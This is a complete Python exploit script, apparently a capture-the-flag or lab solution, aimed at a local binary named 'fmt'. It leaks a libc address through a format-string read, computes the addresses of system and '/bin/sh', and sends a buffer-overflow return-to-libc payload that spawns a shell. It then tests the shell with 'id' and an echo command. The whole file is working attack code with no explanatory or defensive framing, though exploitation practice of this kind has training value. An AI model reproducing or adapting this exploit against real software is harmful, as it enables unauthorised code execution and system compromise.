#!/usr/bin/env python3
import os, pty, subprocess, re, sys, time, select

STDIN_OFF=0x2365a0; SYSTEM_OFF=0x53d20; BINSH_OFF=0x1cb167
RET=0x804901f

def rd(fd,t=1.0):
    out=b''; end=time.time()+t
    while time.time()<end:
        r,_,_=select.select([fd],[],[],0.05)
        if r:
            try: d=os.read(fd,4096)
            except OSError: break
            if not d: break
            out+=d
    return out

def run(extra):
    m,s=pty.openpty()
    p=subprocess.Popen(['./fmt'],stdin=s,stdout=s,stderr=s,close_fds=True)
    os.close(s)
    o=rd(m,0.4); os.write(m,b'%2$p\n'); o+=rd(m,0.4)
    leak=int(re.search(rb'0x[0-9a-f]+',o).group(0),16)
    base=leak-STDIN_OFF; system=base+SYSTEM_OFF; binsh=base+BINSH_OFF
    pl=b'A'*112
    if extra: pl+=RET.to_bytes(4,'little')
    pl+=system.to_bytes(4,'little')+RET.to_bytes(4,'little')+binsh.to_bytes(4,'little')+b'\n'
    os.write(m,pl)
    o1=rd(m,0.5)
    alive1=p.poll()
    os.write(m,b'id\n'); o2=rd(m,1.0)
    alive2=p.poll()
    os.write(m,b'echo M12345\n'); o3=rd(m,1.0)
    alive3=p.poll()
    sys.stderr.write('base=%#x sys=%#x binsh=%#x poll:%s/%s/%s\n'%(base,system,binsh,alive1,alive2,alive3))
    sys.stderr.write('LEAKOUT=%r\n'%o)
    sys.stderr.write('AFTER=%r\n'%(o1+o2+o3))
    try: p.kill()
    except: pass
    os.close(m)

run('--extra' in sys.argv)
